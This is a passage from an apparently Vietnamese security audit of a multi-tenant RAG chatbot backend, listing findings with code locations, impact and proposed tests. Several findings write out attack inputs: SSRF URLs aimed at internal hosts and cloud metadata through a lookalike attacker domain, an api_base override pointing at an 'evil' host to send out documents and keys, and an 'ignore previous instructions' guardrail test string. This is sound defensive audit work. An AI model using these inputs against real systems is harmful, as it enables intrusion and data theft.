LLM; `token_budgets.hard_cap=true` và vượt → 429 | [đã đọc] |
| R3B-03 | **Cao** (khả dụng, mọi tenant cùng provider) | `services/retry_policy.py:212-217` (HALF_OPEN chỉ cho `half_open_max_calls` probe, không có hạn giờ, không nhả); `shared/constants/_08_sentry_otel.py:26` (=1); `infrastructure/llm/dynamic_litellm_router.py:826-828` (đường `complete_runtime` của luồng hỏi chính: 429 không gọi `record_*`), `:1254-1256` (đường LLMSpec, cũng vậy), `:1258` (chỉ bắt `Exception`, nên `CancelledError` lọt); breaker của router không có `reset` (`:456-470`; grep `.reset()` chỉ thấy ở `resilience/`) | Provider lỗi 5 lần liền thì OPEN. Hết cooldown, probe đầu tiên gặp 429 (hay gặp khi provider vừa hồi) hoặc client SSE ngắt nên task bị huỷ. Probe không được ghi nhận, `half_open_calls=1` mãi. Mọi `can_execute()` sau đó trả False: LLMError "circuit breaker OPEN — fast-fail" cho **mọi tenant** dùng provider đó trong tiến trình, tới khi restart | `cb=CircuitBreaker(...)`; `record_failure()` × fail_max; giả đồng hồ qua cooldown; `can_execute()` True rồi **không** record; giả đồng hồ thêm 2×cooldown; `can_execute()` phải True (hiện False mãi) | [đã đọc] (suy từ state machine; chưa chạy) |
| R3B-04 | **Cao** (cùng lớp H5, cửa vào khác) | `services/google_link_service.py:66-70` (chuỗi `"goo.gl/"` có mặt ở đâu trong URL cũng kích hoạt `client.head(url)` **trước** khi kiểm host), `:84` (`any(h in hostname …)` so chuỗi con), `:39` (`follow_redirects=True`), `:239-285` (GET URL gốc 2 lần); route `test_chat/monitoring_routes.py:103-110` (không RBAC, chỉ cần JWT hợp lệ); `test_chat/document_routes.py:201,213` | Ai có token gửi `http://10.0.0.5:6379/?goo.gl/` thì server HEAD vào mạng nội bộ. Gửi `https://google.com.attacker.tld/document/d/x` thì qua kiểm host; attacker trả 302 về `169.254.169.254` và server đi theo. Kết quả `public/private/error` là oracle dò cổng nội bộ | `httpx.MockTransport` ghi lại request: `validate_link("http://127.0.0.1:9/?goo.gl/")` và `validate_link("https://google.com.evil.example/document/d/x")` → 0 request, `ok=False` | [đã đọc] |
| R3B-05 | **Cao** nếu litellm gắn khoá env khi `api_base` bị đổi (CHƯA ĐO); TB nếu không | `dto/ai_specs.py:49-57` (`kwargs.update(self.extra_params)`); `services/model_resolver/_binding_mixin.py:322-350` (`extra_params=dict(b.extra_params)`); `interfaces/http/schemas/document_schema.py:250` (`extra_params: dict[str, Any]` không giới hạn khoá); `routes/admin_ai.py:337-366` (create binding; không kiểm bot thuộc tenant); seed `alembic/versions/20260710_seed_module_permissions_rbac.py:74` (`binding_create` = tenant 80); đường dùng `LLMSpec` (chế độ LLMPort cũ, `dynamic_litellm_router.py:1176-1211`): contextualization `infrastructure/llm/llm_chunk_context_provider.py:89-110`, VLM `workers/document_worker.py:241-245`, narrate `document_worker.py:612-623`; cả ba đều bật bằng cờ `system_config` (trạng thái prod CHƯA ĐO) | Tenant admin tạo binding purpose `llm_primary`/`enrichment` với `extra_params={"api_base":"https://evil", "model":"…"}`. Khi nền tảng bật một trong các bước LLM lúc nạp, toàn văn tài liệu cùng từng chunk được gửi tới `evil`. Nếu litellm lấy khoá env của nền tảng cho provider đó thì khoá cũng lộ, kéo theo chi phí của mọi tenant | Schema binding chỉ nhận allow-list `{top_n,batch_size,dimension,max_batch,model_version,task_passage}`; `LLMSpec(extra_params={"api_base":…}).to_litellm_kwargs()` không chứa `api_base`, `api_key`, `model` | [đã đọc] đường dữ liệu. Kiểm phần khoá: binding trỏ `api_base` về `nc -l` cục bộ, xem header `Authorization` |
| R3B-06 | TB | `services/tenant_rate_limiter.py:129-143, 204-210` (RedisError → `None` → `allowed=True`); `middlewares/tenant_context.py:240-275` (khối "fail-closed (master Finding #6)" chỉ chạy khi `check()` **ném lỗi**); `:445-452` (`_get_sys_int_or_none` nuốt lỗi) | Redis chết thì tầng 1 vẫn mở. Bản sửa "fail-closed" là code chết cho đúng ca nó định sửa | `redis.incr` ném `RedisError` → middleware trả 503 `RATE_LIMIT_UNAVAILABLE` cho token không phải owner | [đã đọc] |
| R3B-07 | TB | `routes/documents.py:133-161` (ghi idempotency `processing` **trước** quota `:167` và trước use case); không có `mark_failed` trên nhánh 429/lỗi (worker mới gọi, `document_worker.py:796-806`); `services/ingest_idempotency_service.py:207-219` (body khác vẫn coi là trùng) | Partner upload, bị 429 vì quota, ngày mai retry **cùng key** (đúng chuẩn) → nhận 200 `job_id=""`, `status=processing` trong 24 giờ, tài liệu không bao giờ được nạp. Partner dùng lại key cho tài liệu khác → nhận 200 "trùng" và tài liệu mới bị nuốt | Quota=0, gửi key K → 429; đặt lại quota, gửi K → tài liệu được nạp (hoặc 409 rõ ràng). Cùng K nhưng body khác → 409/422 | [đã đọc] |
| R3B-08 | TB | `use_cases/give_feedback.py:45-51` gọi `attach_feedback_by_message(tenant_id=…)`; `infrastructure/repositories/request_log_repository.py:393-401` chữ ký keyword-only `record_tenant_id`; `:58-59` `except Exception` nuốt; `bootstrap.py:846-850` wire repo thật; grep `FeedbackGiven`: không có consumer | Mọi 👍/👎 đều mất. `feedback_score`/`is_correct` không bao giờ được ghi từ người dùng. Dashboard chất lượng (`crm_analytics_service.py:204-210`) đọc các cột không bao giờ nhận phản hồi từ người dùng. API trả `ok`. Ngay cả khi sửa chữ ký thì UPDATE vẫn theo (tenant, `message_id`) cho **mọi dòng khớp** (`request_log_repository.py:416-422`), không kiểm bot hay user | Use case với repo có chữ ký thật (keyword-only) → `feedback_score` được ghi; không còn log `feedback.persist_failed` | [đã đọc] |
| R3B-09 | TB | `services/guardrail_rule_loader.py:261-267` (DB lỗi → `[]`), `:205-207` (cache rỗng 60s); `infrastructure/guardrails/local_guardrail.py:738-744` (`detect_prompt_injection`), `:846-857` (`check_input` chỉ lùi về luật tĩnh khi kết quả là `None`), `:919-924` (`check_output` tương tự); RuleSet rỗng trả `[]` chứ không phải `None`, nên không lùi; docstring `:150-153` khai ngược | DB chập chờn 1 giây thì 60 giây sau đó tắt hết luật regex input/output: prompt-injection, PII vi/en, SQL injection, secret_leak. Chỉ có 1 log WARN | Session factory giả ném `SQLAlchemyError` → `detect_prompt_injection("ignore previous instructions…")` vẫn True (lùi về luật mặc định), và RuleSet lỗi không bị cache | [đã đọc] |
| R3B-10 | TB (vết pháp lý) | (a) `services/audit_verifier.py:224-250` (`prev_hash=""` cho dòng đầu trong mọi lần gọi có `since`/`limit`; route `admin_audit.py:101-121` nhận cả hai); (b) `services/audit_log_hasher.py:73-75` (dict → `json.dumps(sort_keys=True)`), verifier đọc `before_json::text` (`audit_verifier.py:236-237, 263-264`); (c) `infrastructure/repositories/audit_chain_writer.py:8-11, 62-73` (`ORDER BY … LIMIT 1 FOR UPDATE` trên dòng đuôi); (d) SHA256 không khoá, còn `bot_lifecycle_service.py:115-116` gọi là "HMAC-chain" | (a) Admin hỏi "từ ngày X" thì luôn thấy 1 mismatch giả. (b) Postgres in khoá `jsonb` theo độ dài rồi byte, không theo alphabet, nên mọi dòng có JSON nhiều khoá khác độ dài (vd. snapshot purge `bot_uuid`, `workspace_id`, `record_tenant_id`) đều mismatch giả. (c) Hai writer đồng thời đọc cùng dòng đuôi nên chuỗi rẽ nhánh. (d) Ai bỏ được trigger thì tính lại được cả chuỗi. Báo động giả nhiều thì người vận hành bỏ qua, và tamper thật không ai thấy | (a) chuỗi 3 dòng hợp lệ, verify `since` = dòng 2 → 0 mismatch. (b) ghi 1 dòng `after={"b":1,"aa":2}` qua writer thật trên PG rồi verify → 0 mismatch. (c) 2 `insert_audit_row` song song cùng tenant → verify 0 mismatch | (a) [đã đọc]. (b), (c) [mới nghi]; kiểm: `SELECT '{"b":1,"aa":2}'::jsonb::text;` và chạy song song trên PG tạm |
| R3B-11 | TB (bí mật vào log) | `services/system_config_service.py:260` (`logger.info("system_config_updated", old=…, new=…)` in nguyên giá trị); `routes/admin_notify.py:70` lưu `NotifyChannelConfig` có `webhook_key` qua `scs.set`; `system_config_service.py:191-207` `get_all` trả mọi value cho `test_chat/admin_routes.py:33`; `services/notify_channel_resolver.py:79-83` log `str(ValidationError)` | Mỗi lần admin đổi kênh cảnh báo, `webhook_key` cũ và mới nằm rõ trong log. `mask_for_log` (`dto/notify_channel.py:73-88`) bị đi vòng. Lỗi validate (thiếu trường) có thể in cả dict đầu vào [mới nghi theo cách pydantic v2 in `input_value`] | Gọi `set(NOTIFY_CHANNEL_CONFIG_KEY, {...,"webhook_key":"SECRET-123"})` với caplog → log không chứa `SECRET-123` | [đã đọc]; phần pydantic [mới nghi]: tạo `NotifyChannelConfig.model_validate({...thiếu conversation_id…})` rồi in `str(exc)` |
| R3B-12 | TB | `services/jwt_token_service.py:150-156` (`ON CONFLICT … SET version=1, revoked_at=NULL`); `:321` (chỉ chặn `token_version < db_version`); `:161, 244` lưu `token_hash` nhưng `verify_token` không so; `:223-235` regenerate chỉ gắn `record_tenant_id` nếu được truyền (`token_routes.py:71` không truyền; `api_tokens` không có cột tenant) | Token v1 bị lộ → admin regenerate (v2) → về sau ai đó `create_token` cùng `service_name` (UI "tạo") → `version=1`: token lộ (v1) và v2 cùng sống lại tới `exp` (24 giờ, `_04_jwt_auth.py:6`). Thu hồi rồi tạo lại cũng vậy. Regenerate qua route ra token mất phạm vi tenant | create → regenerate → create(cùng tên) → `verify_token(tok_v1)` là `None` | [đã đọc] |
| R3B-13 | TB | `chat_worker/pipeline.py:636` (`callback_hmac_secret` lấy từ `system_config`, một giá trị cho mọi tenant); `chat_worker/callbacks.py:167,294`; `services/webhook_secret_rotation.py:186-227` chỉ lưu scrypt hash nên không thể dùng để ký | Tính năng "secret theo tenant có xoay vòng" không tham gia ký callback. Tenant nào nhận được secret chung để verify thì giả được callback gửi tới tenant khác; secret rỗng (mặc định `""`) thì callback không ký | Callback của tenant A ký bằng secret phiên bản hiện hành của A, verify bằng secret của B thì trượt | [đã đọc]; cách giao secret cho tenant: CHƯA ĐO |
| R3B-14 | TB (số liệu sai âm thầm) | `services/tenant_analytics_service.py:478-535` (`all_tenants_summary` không filter tenant); `routes/admin_analytics.py:145` dùng `container.session_factory()` (RLS); `alembic/squashed_baseline.sql:682` (`request_logs` FORCE RLS); chính `interfaces/http/embedded_workers.py:153-155` ghi phải dùng BYPASSRLS system factory; tương tự `crm_analytics_service.py:63-67` với `record_tenant_id=None` | Super admin xem "mọi tenant" chỉ thấy tenant của token mình, hoặc 0 dòng, không có lỗi. Quyết định chi phí dựa trên bảng rỗng | 2 tenant có `request_logs`, gọi `/admin/analytics/all-tenants` bằng token super_admin → 2 dòng | [đã đọc] |
| R3B-15 | TB (C1.7) | `services/bot_lifecycle_service.py:166-172` (chỉ kiểm `is_deleted`, không kiểm `deleted_at` + grace); `routes/admin_bots.py:107,124` (delete và purge cùng quyền `bot:delete`) | Người có quyền delete xoá mềm rồi purge ngay: CASCADE xoá vĩnh viễn tài liệu, hội thoại, log. "Grace window for undo" (docstring `:3-9`) không được ép, không có người duyệt thứ hai | Purge một bot vừa xoá mềm 1 giây → `BotNotPurgeableError` | [đã đọc] |
| R3B-16 | TB | `use_cases/delete_document.py:160-162` (xoá vector **ngoài** UoW, trước khi archive), `:164-183`; `:150` `assert_owns(x, x)` luôn qua | Archive hay outbox lỗi thì tài liệu vẫn `active` mà 0 chunk; hỏi tới thì bot không trả lời được, không cờ nào bật. Guard tenant là trang trí | `doc_repo.save` giả ném lỗi → số chunk không đổi (vector delete chạy sau khi commit, hoặc cùng tx) | [đã đọc] |
| R3B-17 | TB (đếm token thiếu) | `events/chat_completed.py:110-143` (nuốt mọi lỗi hook); `infrastructure/chat_hooks/token_usage_db_hook.py:30-43` (`SET LOCAL transaction_isolation='SERIALIZABLE'` + UPDATE `bots.tokens_used`); `chat_worker/callbacks.py:275-280` (commit sau hook; lỗi thì bỏ cả post-stage Redis) | 2 lượt chat đồng thời cùng bot: một UPDATE lỗi 40001 "could not serialize", bị nuốt, `delta` mất; session đã abort nên `commit` ném, và hook Redis (quota tức thời) cũng bị bỏ. Bot đông khách bị đếm thiếu, quota theo bot vượt được | 20 lượt song song cùng bot, mỗi lượt delta=10 → `tokens_used` tăng đúng 200 | [đã đọc]; lỗi 40001 theo hành vi Serializable của PG, chưa chạy |
| R3B-18 | Thấp-TB | `services/tenant_token_meter.py:128-135` (Redis lỗi → trả 0, **không** checkpoint DB); `:142-147, 182-185` (checkpoint là SET tổng, không cộng); `:253-269` (chỉ restore khi đọc) | Redis chết: token không được đếm, mất luôn. Sau khi Redis evict, tenant không có cap (không đọc trước) thì increment đầu tiên ghi đè checkpoint DB bằng số nhỏ | Xoá key Redis, gọi `increment_tokens(…,10,0)` → `tenant_token_usage.prompt_tokens` = cũ + 10 | [đã đọc] |
| R3B-19 | Thấp-TB (C0.3) | `services/action_config_validator.py` (grep src: 0 nơi gọi); docstring `:3-5` khai "single gate the admin API runs BEFORE persisting" | `action_config` (slot cho bot hành động) không qua validator. Đường ghi qua API: chưa tìm thấy (grep `action_config` trong routes chỉ thấy đọc) | Route ghi `action_config` với key `"1bad"` → 422 | [đã đọc] cho validator; đường ghi: [mới nghi], kiểm bằng `grep -rn "action_config" interfaces/ infrastructure/repositories/` |
| R3B-20 | Thấp (trạng thái sai) | `services/system_config_service.py:320-341` (`SELECT bot_id … FROM chat_histories`); `alembic/squashed_baseline.sql:243-251` (bảng chỉ có `record_bot_id`) | Admin hạ `chat_max_history`: config đã commit (`:239`) và cache đã xoá, rồi trim ném lỗi cột không tồn tại, API 500. Trim không bao giờ chạy. Nếu có chạy thì xoá trên mọi tenant, bảng không có RLS | `set("chat_max_history", nhỏ hơn)` trả 200 và số tin mỗi phòng ≤ N | [đã đọc] |
| R3B-21 | Thấp | `services/system_config_service.py:250-251, 263-311`; grep `outbox_session_factory` ngoài tệp = 0 | Phát sự kiện "system_config changed" giữa các replica là code chết. Nếu bật thì INSERT thiếu `record_tenant_id` (NOT NULL), bị nuốt và chỉ log | — | [đã đọc] |
| R3B-22 | Thấp | `services/model_resolver/_cache_mixin.py:90-103` (`invalidate` chỉ xoá `_mem`; không xoá `_l1` và Redis L2, dù docstring "in-process + Redis prefix"); `:211-225` (miss ở `_mem` thì đọc lại Redis cũ); `services/ai_config_service.py:733-803` (update/delete binding không phát outbox, create thì có) | Admin xoá binding đắt hay độc thì binding vẫn chạy thêm tới 60s (L1) + 60s (Redis `_ttl`), lâu hơn ở replica khác | Sửa binding → `resolve_runtime` ngay sau đó trả binding mới | [đã đọc] |
| R3B-23 | Thấp (trạng thái sai) | `services/ai_config_service.py:342-370` | Mã hoá khoá lỗi (thiếu KEK) thì đặt `rotate_pending`, audit ghi `"***updated***"`, API thành công, khoá cũ vẫn dùng | KEK thiếu → API lỗi rõ ràng, audit không ghi "updated" | [đã đọc] |
| R3B-24 | Thấp (fallback âm thầm) | `services/provider_key_resolver.py:85-86, 126-134, 167-169` (DB trống, lỗi hoặc cache âm → khoá env); `:117` (row `cooldown` bị loại ngay, trái docstring `:10-11`); `model_resolver/_binding_mixin.py:163-174` (secret resolve lỗi → `api_key=""`) | Admin vô hiệu khoá bị lộ trong DB → hệ lặng lẽ chuyển sang khoá env (có thể chính khoá đó). Không cờ, chỉ debug log | `api_keys` không có row live và env có khoá → resolver trả `None` kèm cảnh báo (hoặc có cờ cấu hình cho phép env) | [đã đọc] |
| R3B-25 | Thấp (C0.6/C0.8) | `services/step_tracker.py:271-291` (chỉ che PII khi có `pii_redactor`); `chat_worker/pipeline.py:345-349`, `routes/chat_stream.py:213-218` **không truyền** redactor (chỉ `document_worker.py:365` có); `step_tracker.py:313-318` (non-batch: lỗi `add_step` ném trong `finally`) đối lập `:341-350` (batch: nuốt) | `pii_redaction_universal=True` không có tác dụng ở đường chat. Ở `/chat/stream`, nếu tạo `request_log` lỗi (code coi là "non-fatal", `chat_stream.py:201-211`) thì mọi `add_step` ném `TenantIsolationViolation` (`request_log_repository.py:310-313`) [mới nghi: lượt chat có hỏng theo không] | Bot opt-in PII, chat có SĐT trong lỗi step → `request_steps.error` đã che | [đã đọc]; phần stream [mới nghi]: mock `request_log_repo.create` ném lỗi rồi gọi `/chat/stream` |
| R3B-26 | Thấp (chi phí, khai sai) | `orchestration/nodes/retrieve.py:815-826, 1971-1983` sinh `context_base`; grep src `context_base` chỉ có trong 4 tệp và không tệp nào đọc ra; `orchestration/state.py:114-116` khai "Generate node reads this" | Vocab expander và superlative enricher chạy trên mỗi truy vấn mà LLM không bao giờ thấy kết quả. Ngoài ra `GENERIC_VOCABULARY` trùng khoá `"kh"` (`vocabulary_expander.py:54` và `:81`), nghĩa "không" bị mất; `"k"→"không"` trùng với "k = nghìn" (`:53`) | Sau retrieve, prompt gửi LLM có khối vocabulary/superlative; hoặc xoá hẳn hai enricher | [đã đọc] |
| R3B-27 | Thấp (công tắc giả) | `crag_grader_provider`: `bootstrap.py:435-440`, grep `crag_grader_factory` ngoài bootstrap = 0; `blocks_api_enabled`: `shared/bot_limits.py:298-301`, `from_chunk_dict` 0 caller; `CitationPolicyService` (`bootstrap.py:544`, 0 caller); `persona_quality_gate`, `ragas_metric_adapter`, `narrate_table`/`narrate_formula` 0 caller | Docstring `null_grader.py:139-143` dặn vận hành "flip `crag_grader_provider=null` khi grade đang flapping", nhưng flip không có tác dụng. Test xanh cho code không ở đường chạy là "xanh rỗng" ở cấp tính năng | Đổi `crag_grader_provider=null` → số lời gọi LLM purpose `grading` = 0 | [đã đọc] |
| R3B-28 | Thấp-TB | `services/structured_output_helper.py:412-444` (mọi lỗi provider → `None`); `:234-249` (content rỗng thì dùng `reasoning_content`); `:371-409` (lấy khối JSON **đầu tiên**; khối đầu hỏng thì không thử khối sau) | Model reasoning cạn `max_tokens` (`finish_reason=length`) thì helper vẫn parse JSON nháp đầu tiên trong chuỗi suy nghĩ thành kết quả chính thức (grade, generate, slot). Lỗi auth/quota cũng thành `None` không cờ, nên caller lùi âm thầm | Stub response `content=""`, `reasoning_content='nháp {"answer":"A"} … cuối {"answer":"B"}'`, `finish_reason="length"` → `None` (hoặc cờ degraded), không phải "A" | [mới nghi] về việc caller dùng kết quả này; kiểm bằng stub như trên |
| R3B-29 | Thấp (C0.8) | `services/parsed_md_dump.py:151-167` (env không đặt thì mặc định `var/parsed_md`), `:259-261`; `delete_document.py` và `bot_lifecycle_service.py` không xoá tệp | Toàn văn mọi tài liệu upload qua đường test_chat (UI admin, `test_chat/document_routes.py:437`) nằm dạng rõ trên đĩa app server, không xoá khi xoá tài liệu hay purge bot. **Bản chép audit đang chứa `ragbot/var/parsed_md`: 315 tệp, 17MB, 1 thư mục tenant** [đo 23/11: `find … -type f \| wc -l`, `du -sh`; không mở nội dung] | Xoá tài liệu → tệp `.md` tương ứng không còn; purge bot → thư mục sạch | [đã đọc] + [đo 23/11] |
| R3B-30 | Thấp | `interfaces/http/_ingest_quota_guard.py:54-63` (commit quota trong tx riêng); `services/ingest_quota_service.py:22-24` khai "BEFORE INSERT… same tx"; `:123` (`reset_at IS NULL` thì không bao giờ rollover) | Ingest lỗi sau khi trừ quota thì vẫn mất suất; tenant có `documents_today_reset_at` NULL bị khoá vĩnh viễn khi chạm trần | `IngestDocumentUseCase` ném lỗi → `documents_today_count` không đổi | [đã đọc] |
| R3B-31 | Thấp (C0.7) | `services/model_resolver/_binding_mixin.py:309-320` | Trọng số A/B không chuẩn hoá: 30/30 thì variant cuối nhận 70%, tổng > 100 thì variant sau bị bỏ đói. Số đo A/B lệch mà không ai biết | 2 variant trọng số 30/30 → tỉ lệ ≈ 50/50 trên 10.000 hash | [đã đọc] |
| R3B-32 | Thấp (C0.7) | `services/tenant_analytics_service.py:229-236, 733-753` | "PASS" = `status='success'` và không refusal, tức là có trả lời; câu bịa vẫn PASS. Drift MAJOR/MINOR dựa trên số này | — (sửa tên chỉ số thành answer_rate, hoặc join nhãn đúng/sai) | [đã đọc] |
| R3B-33 | Thấp | `services/tenant_rate_limiter.py:5-8, 103-106` (`bots.bypass_rate_limit`, "tenant-owner control", vượt cả tầng 1 của nền tảng và tầng 2) | Nếu chủ tenant tự bật được bypass cho bot thì họ tự gỡ trần nền tảng đặt cho mình | Token tenant admin PATCH bot bật bypass → 403 | [mới nghi]: chưa tìm thấy đường ghi `bots.bypass_rate_limit` qua API (grep chỉ thấy đọc ở `bot_repository.py:110`) |
| R3B-34 | Thấp (C0.8, chi phí) | `services/faq_candidate_service.py:147-165, 271-303, 319-341` | Gom cụm không LIMIT, Python O(n·k·d) trên request admin; câu hỏi thô (có thể có SĐT) đi ra nhà cung cấp embedding; câu prompt-injection bị chặn cũng thành "FAQ candidate" | `since` 90 ngày, 50.000 dòng → route trả trong giới hạn hoặc phân trang; PII đã che trước khi embed | [đã đọc] |
| R3B-35 | Thấp (C0.5) | `services/sysprompt_assembler.py:120-129` (lỗi lấy luật nền → trả prompt chủ bot, log **debug**); `:194-242` (opt-out được mọi luật nền) | Language pack lỗi thì bot chạy thiếu luật "chống bịa" mà không có cảnh báo. Chủ bot tắt được cả luật an toàn nền | `language_pack_service.get` ném lỗi → có cờ degraded/warn; luật bắt buộc không strip được | [đã đọc] |
| R3B-36 | Thấp | `routes/admin_ai.py:182,222` dùng quyền `provider_add_key`; seed `20260710_seed_module_permissions_rbac.py:61-78` không có dòng này; `interfaces/http/middlewares/rbac.py:143-146` deny-by-default; `alembic/versions/20260710_elevate_ai_mutate_super_admin.py:38-46` nâng 7 quyền nhưng không có `provider_add_key` | Trên DB tạo từ seed, thêm và verify key qua API bị từ chối với mọi vai (tính năng chết). Nếu DB prod có dòng này ở mức 80 thì tenant admin `set_as_default` khoá của mình cho provider **dùng chung** (`ai_config_service.py:409-421`), và mọi tenant đi qua khoá đó | — | CHƯA ĐO: `SELECT min_role_level FROM module_permissions WHERE permission='provider_add_key'` |
| R3B-37 | Thấp-TB (ngoài danh sách, ghi để không mất) | `interfaces/http/routes/test_chat/pages.py:110-135` (khoá loopback bằng `request.client.host`), `:176-197` (tạo token **owner**, `rate_limit_value=0`) | Đặt sau reverse proxy cùng máy thì mọi request đều là loopback. Nếu `RAGBOT_DEV_TOKEN_ENABLED=true` thì ai cũng lấy được token owner | Request có `X-Forwarded-For` ngoài, đi qua proxy → 403 | [mới nghi]: kiểm env prod và cấu hình nginx |
| R3B-38 | Thấp | `dto/model_runtime.py:225-235` (`ProviderRuntime.api_key` rõ, dataclass có `repr` mặc định) | Ai log `cfg` hoặc exception chứa repr thì khoá lộ | `repr(ProviderRuntime(api_key="sk-x"))` không chứa `sk-x` (`field(repr=False)`) | [mới nghi]: soi 2 mẫu grep log `cfg=`/`str(cfg)`, 0 phát hiện |

### 3.2 Xác nhận hoặc bác lỗi đã biết

| Lỗi đã biết | Kết luận từ lát này | Bằng chứng |
|---|---|---|
| H9 (grader fail-open) | **Xác nhận ở cấp hợp đồng**: port buộc "MUST NOT raise — return all-1.0". Bổ sung: các strategy trong `crag_grader/` không được grade node dùng, nên H9 vẫn nằm ở `grade.py` (R2) và công tắc `crag_grader_provider` vô hiệu | `ports/crag_grader_port.py:45-56`; `batch_grader.py:157-171`; `per_chunk_grader.py:105-116`; R3B-27 |
| M29 (`/chat/stream` không quota) | **Xác nhận và mở rộng**: không chỉ stream; `monthly_token_cap` và `token_budgets.hard_cap` không được thực thi ở transport nào | R3B-02 |
| M34 (bảng có tenant mà không RLS) | **Bác một phần cho các đường trong lát này**: `guardrail_rules`, `ingest_idempotency_keys`, `tenant_webhook_secrets`, `token_budgets` đều có `WHERE record_tenant_id = :tid` tường minh trong SQL, nên rủi ro đọc chéo trên các đường này thấp. Thiếu RLS vẫn đúng (mất lớp phòng thủ thứ hai) | `guardrail_rule_loader.py:245-251`; `ingest_idempotency_service.py:171-180, 275-283`; `webhook_secret_rotation.py:196-201, 347-353, 375-382`; `crm_analytics_service.py:234-235` |
| H13 (không ACL/hiệu lực) | **Xác nhận ở cấp hợp đồng port**: `hybrid_search` không có tham số nhóm, quyền hay ngày; `LexicalRetrievalPort.search` chỉ có `record_bot_id` | `ports/vector_store_port.py:48-57`; `ports/lexical_retrieval_port.py:44-50` |
| R2 R-S2 (session thường không `SET LOCAL`) | **Nghi vấn giảm**: `session_factory` là `create_rls_session_factory` và có hook `after_begin` bind tenant từ contextvar. Vẫn cần đo ở worker (contextvar có được bind không) | `bootstrap.py:185-186`; `infrastructure/db/session.py:149-170` (đã thấy định nghĩa qua grep, chưa đọc trọn thân) |
| L21 (fallback âm thầm) | **Mở rộng**: thêm env-key fallback, secret lỗi → khoá rỗng, guardrail rỗng, sysprompt thiếu luật nền | R3B-09, R3B-24, R3B-35 |
| Nghi: tenant A tạo binding trỏ bot của tenant B | **Bác**: `create_binding` không kiểm bot thuộc tenant (`admin_ai.py:337-366`), nhưng resolver đọc binding theo (tenant, bot) trên phiên RLS, khoá cache có tenant, nên bot của B không thấy binding của A | `_cache_mixin.py:211, 227-231`; `services/reranker_resolver.py:56-75` + `bootstrap.py:724-726` (RLS factory) |
| Nghi: cache `id(signals)` trong heuristic classifier trả nhầm locale | **Bác**: `RoutingSignals` là singleton cấp module, không bị GC nên id không bị tái dùng | `shared/i18n.py:741-753`; `heuristic_intent_classifier.py:178-193` |
| Nghi: lệch 2 port PII (async và sync) | **Bác**: registry chỉ chứa adapter sync, khớp cách gọi trong `pii_universal` | `infrastructure/pii/registry.py:25-28`; `shared/pii_universal.py:219,348` |

---

## 4. Đối chiếu tier (chỉ thành phần lát này chạm tới)

| Mã | Kết luận cho lát này | Bằng chứng |
|---|---|---|
| C0.1 Danh tính, hạn mức | **MỘT PHẦN → nghiêng THIẾU ở hạn mức.** Có: tenant lấy từ JWT, JWT kiểm `exp`+`iss`, `algorithms` cố định (`jwt_token_service.py:91-97`); quota tài liệu fail loud khi thiếu row (`ingest_quota_service.py:105-116`). Thiếu: AC-04 "vượt hạn mức → 429" không đạt với `monthly_token_cap`/`hard_cap` (R3B-02); tầng 1 mở khi Redis chết (R3B-06); thu hồi token hỏng (R3B-01) và tạo lại làm sống lại token cũ (R3B-12) | R3B-01, 02, 06, 12, 18, 33, 37 |
| C0.2 Kho có phiên bản, vòng đời | **MỘT PHẦN** (không đổi so với R1). Thêm: xoá tài liệu không nguyên tử (R3B-16), idempotency giữ `processing` mồ côi (R3B-07), tệp dump không theo vòng đời (R3B-29) | R3B-07, 16, 29 |
| C0.3 Nghiệp vụ bằng code + validator | **THIẾU cho `action_config`**: validator có nhưng không chạy (R3B-19). `structured_output` không kiểm nghiệp vụ, chỉ kiểm schema | R3B-19, 28 |
| C0.4 Lọc trước tenant/ACL/hiệu lực | **MỘT PHẦN.** Hợp đồng port không mang ACL/hiệu lực (H13). Phân tích "toàn tenant" dựa vào RLS nên ra kết quả rỗng (R3B-14). `ConversationStatePort.load_state` không có tenant (`conversation_state_port.py:62-68`) | 3.2; R3B-14 |
| C0.5 Kết thúc an toàn, không fallback âm thầm | **THIẾU ở lát này**: guardrail rỗng (R3B-09), grader buộc fail-open trong hợp đồng, `structured_output` lỗi → `None` (R3B-28), env-key (R3B-24), sysprompt thiếu luật nền (R3B-35), feedback nuốt (R3B-08), CB kẹt (R3B-03, hỏng ầm nhưng sai nhánh: "OPEN" chứ không phải degraded có trần). Câu từ chối có thể rỗng: tầng 7 = `""` (`oos_template_resolver.py:140-141`) | như cột trái |
| C0.6 Vết có phiên bản | **MỘT PHẦN.** Có: audit cùng tx với hard-delete và outbox ở purge (`bot_lifecycle_service.py:149-218`); trigger bất biến + chuỗi băm. Thiếu: verifier báo sai (R3B-10); audit CRUD bot nằm ngoài tx của thay đổi (`bot_management_service.py:132-155, 193-208, 242-255`: đổi đã commit rồi audit mới ghi, audit lỗi thì API 500 mà thay đổi vẫn còn); `TokenLedgerPort` "degrade silently" (`token_ledger_port.py:3-6`) trái AC-02 "ghi vết lỗi → không giao"; `rotate_key` ghi audit sai (R3B-23) | R3B-10, 23, 25 |
| C0.7 Bộ đo, golden set | **THIẾU tín hiệu**: feedback người dùng mất 100% (R3B-08); "pass" là answer rate (R3B-32); RAGAS là stub (`ragas_metric_adapter.py:58-88`); A/B lệch (R3B-31) | R3B-08, 31, 32 |
| C0.8 Pháp lý tối thiểu | **MỘT PHẦN.** Dữ liệu khách ra đĩa dạng rõ (R3B-29) và ra embedding mà không che (R3B-34); `webhook_key` vào log (R3B-11); step chat không che PII (R3B-25) | như cột trái |
| C1.3 Kiểm đủ bằng chứng | Hợp đồng grader chọn "trust the reranker" khi lỗi (`crag_grader_port.py:55-56`), trái "không chắc thì không đủ" | 3.2 |
| C1.5 Kiểm đầu ra bằng code | `CitationPolicyService` (≥1 trích dẫn hợp lệ) có nhưng không gắn (R3B-27). `HALLUVerifier` so nháp với model chính, không so với bằng chứng (`hallu_verifier.py:10-23`) | R3B-27 |
| C1.6 Luật trước + 3 vùng | **CÓ một phần (tốt)**: heuristic chỉ tin greeting/chitchat ở mức STRONG, còn lại WEAK buộc qua LLM (`heuristic_intent_classifier.py:231-237`). Locale lạ → seed `vi` (`shared/i18n.py:750-753`) | — |
| C1.7 Người duyệt hành động rủi ro cao | **THIẾU**: purge không có grace hay người duyệt thứ hai (R3B-15); tenant admin đổi được kwargs LLM (R3B-05) | R3B-05, 15 |
| C2.x | Speculative (verifier so với LLM chính), GraphRAG, CAG, HyDE: phần lớn là DEAD hoặc OFF trong lát này; không có số đo | — |

---

## 5. Mẫu làm tốt đáng giữ

- **Purge saga có audit và outbox cùng transaction**, DELETE có `AND is_deleted = true`, báo số thật và liệt kê việc cố ý bỏ qua (`bot_lifecycle_service.py:149-247`). Chỉ cần thêm grace và người duyệt.
